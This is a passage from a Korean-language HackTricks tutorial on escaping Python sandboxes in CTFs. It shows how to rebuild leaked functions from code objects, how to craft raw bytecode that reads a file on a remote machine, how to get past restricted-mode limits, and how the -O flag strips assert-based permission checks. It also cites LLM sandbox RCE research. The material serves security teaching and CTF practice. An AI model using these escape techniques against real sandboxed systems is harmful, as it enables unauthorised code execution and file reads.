    def calc_flag(flag_rot2):
        return ''.join(chr(ord(c)-2) for c in flag_rot2)
    if some_input == var2:
        return calc_flag("VjkuKuVjgHnci")
    else:
        return "Nope"
```

### code object 만들기

먼저 **code object를 만들고 실행하는 방법**을 알아야 leak된 function을 실행할 수 있습니다:

```python
code_type = type((lambda: None).__code__)
# Check the following hint if you get an error in calling this
code_obj = code_type(co_argcount, co_kwonlyargcount,
               co_nlocals, co_stacksize, co_flags,
               co_code, co_consts, co_names,
               co_varnames, co_filename, co_name,
               co_firstlineno, co_lnotab, freevars=None,
               cellvars=None)

# Execution
eval(code_obj) #Execute as a whole script

# If you have the code of a function, execute it
mydict = {}
mydict['__builtins__'] = __builtins__
function_type(code_obj, mydict, None, None, None)("secretcode")
```

> [!TIP]
> Python 버전에 따라 `code_type`의 **매개변수** 순서가 **다를 수 있습니다**. 실행 중인 Python 버전에서 매개변수의 순서를 확인하는 가장 좋은 방법은 다음 명령을 실행하는 것입니다:
>
> ```
> import types
> types.CodeType.__doc__
> 'code(argcount, posonlyargcount, kwonlyargcount, nlocals, stacksize,\n      flags, codestring, constants, names, varnames, filename, name,\n      firstlineno, lnotab[, freevars[, cellvars]])\n\nCreate a code object.  Not for the faint of heart.'
> ```

### 유출된 함수 재생성

> [!WARNING]
> 다음 예제에서는 함수 코드 객체에서 직접 함수 재생성에 필요한 모든 데이터를 가져옵니다. **실제 예제**에서는 함수 **`code_type`**을 실행하는 데 필요한 모든 **값**을 **유출해야 합니다**.

```python
fc = get_flag.__code__
# In a real situation the values like fc.co_argcount are the ones you need to leak
code_obj = code_type(fc.co_argcount, fc.co_kwonlyargcount, fc.co_nlocals, fc.co_stacksize, fc.co_flags, fc.co_code, fc.co_consts, fc.co_names, fc.co_varnames, fc.co_filename, fc.co_name, fc.co_firstlineno, fc.co_lnotab, cellvars=fc.co_cellvars, freevars=fc.co_freevars)

mydict = {}
mydict['__builtins__'] = __builtins__
function_type(code_obj, mydict, None, None, None)("secretcode")
#ThisIsTheFlag
```

### 방어 우회

이 게시물 앞부분의 이전 예시에서 **`compile` 함수를 사용해 임의의 python 코드를 실행하는 방법**을 볼 수 있습니다. 이는 루프 등을 포함한 **전체 스크립트를 한 줄로** 실행할 수 있다는 점에서 흥미롭습니다(그리고 **`exec`**를 사용해도 똑같이 할 수 있습니다).\
어쨌든, 로컬 머신에서 **compiled object**를 **만들고** 이를 **CTF 머신**에서 실행하는 것이 유용할 때도 있습니다(예를 들어 CTF에 `compiled` 함수가 없는 경우).

예를 들어, _./poc.py_를 읽는 함수를 직접 컴파일하고 실행해 봅시다:

```python
#Locally
def read():
    return open("./poc.py",'r').read()

read.__code__.co_code
't\x00\x00d\x01\x00d\x02\x00\x83\x02\x00j\x01\x00\x83\x00\x00S'
```

```python
#On Remote
function_type = type(lambda: None)
code_type = type((lambda: None).__code__) #Get <type 'type'>
consts = (None, "./poc.py", 'r')
bytecode = 't\x00\x00d\x01\x00d\x02\x00\x83\x02\x00j\x01\x00\x83\x00\x00S'
names = ('open','read')

# And execute it using eval/exec
eval(code_type(0, 0, 3, 64, bytecode, consts, names, (), 'noname', '<module>', 1, '', (), ()))

#You could also execute it directly
mydict = {}
mydict['__builtins__'] = __builtins__
codeobj = code_type(0, 0, 3, 64, bytecode, consts, names, (), 'noname', '<module>', 1, '', (), ())
function_type(codeobj, mydict, None, None, None)()
```

`eval`이나 `exec`에 접근할 수 없다면 **제대로 된 함수**를 만들 수 있지만, 이를 직접 호출하면 보통 _restricted mode에서는 constructor에 접근할 수 없습니다_라는 오류가 발생합니다. 따라서 이 함수를 호출하려면 **restricted environment에 속하지 않는 함수가 필요합니다.**

```python
#Compile a regular print
ftype = type(lambda: None)
ctype = type((lambda: None).func_code)
f = ftype(ctype(1, 1, 1, 67, '|\x00\x00GHd\x00\x00S', (None,), (), ('s',), 'stdin', 'f', 1, ''), {})
f(42)
```

## 컴파일된 Python 디컴파일하기

[**https://www.decompiler.com/**](https://www.decompiler.com) 같은 도구를 사용하면 주어진 컴파일된 Python 코드를 **디컴파일**할 수 있습니다.

**이 튜토리얼을 확인하세요**:


{{#ref}}
../../basic-forensic-methodology/specific-software-file-type-tricks/.pyc.md
{{#endref}}

## 기타 Python

### Assert

최적화 옵션 `-O`를 사용해 Python을 실행하면 assert 문과 **debug** 값에 따라 실행되는 모든 코드가 제거됩니다.\
따라서 다음과 같은 검사는:<sup>[[6]](#references)</sup>

```python
def check_permission(super_user):
    try:
        assert(super_user)
        print("\nYou are a super user\n")
    except AssertionError:
        print(f"\nNot a Super User!!!\n")
```

우회됩니다

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [Pyjail](https://lbarman.ch/blog/pyjail/)
- [2] [Python Sandbox Escape - CTF Wiki](https://ctf-wiki.github.io/ctf-wiki/pwn/linux/sandbox/python-sandbox-escape/)
- [3] [Python sandbox 탈출하기 (NdH 2013 quals writeup)](https://blog.delroth.net/2013/03/escaping-a-python-sandbox-ndh-2013-quals-writeup/)
- [4] [Python 'sandbox' 탈출](https://gynvael.coldwind.pl/n/python_sandbox_escape)
- [5] [eval은 정말 위험하다](https://nedbatchelder.com/blog/201206/eval_really_is_dangerous.html)
- [6] [assertion으로 해킹당할 수 있는 방법](https://infosecwriteups.com/how-assertions-can-get-you-hacked-da22c84fb8f6)
- [7] [CVE-2023-33733 (ReportLab rl_safe_eval 표현식 평가 RCE) – NVD](https://nvd.nist.gov/vuln/detail/cve-2023-33733)
- [8] [c53elyas/CVE-2023-33733 PoC 및 write-up](https://github.com/c53elyas/CVE-2023-33733)
- [9] [0xdf: University (HTB) – xhtml2pdf/ReportLab CVE-2023-33733 악용을 통한 RCE 획득](https://0xdf.gitlab.io/2025/08/09/htb-university.html)
- [10] [0xdf: HTB Interpreter – Mirth Connect XStream RCE, Mirth 해시 크래킹, Flask f-string eval 권한 상승](https://0xdf.gitlab.io/2026/05/30/htb-interpreter.html)
- [11] [SECCON CTF 2022 Quals: 작성자 writeup (영어)](https://blog.arkark.dev/2022/11/18/seccon-en/#misc-latexipy)
- [12] [LLM RCE의 구조 - CyberArk Threat Research Blog](https://www.cyberark.com/resources/threat-research-blog/anatomy-of-an-llm-rce)
- [13] [BuckeyeCTF 2024 작성자 writeup](https://corgi.rip/posts/buckeye-writeups/)
- [14] [GeeksforGeeks – Python str.format()의 취약점](https://www.geeksforgeeks.org/vulnerability-in-str-format-in-python/)
- [15] [ur4ndom – GCTF 2022 Treebox](https://ur4ndom.dev/posts/2022-07-04-gctf-treebox/)
- [16] [checkoway.net - 단상 - Pickle](https://checkoway.net/musings/pickle)
- [17] [AWS MCP Python Sandbox 깨기](https://xplo1t-sec.github.io/posts/breaking-the-aws-mcp-python-sandbox/)
- [18] [PEP 634 - 구조적 패턴 매칭: 명세](https://peps.python.org/pep-0634/#class-patterns)
- [19] [Python 문서 - 내장 함수: `eval()` 및 `str()`](https://docs.python.org/3/library/functions.html)

{{#include ../../../banners/hacktricks-training.md}}
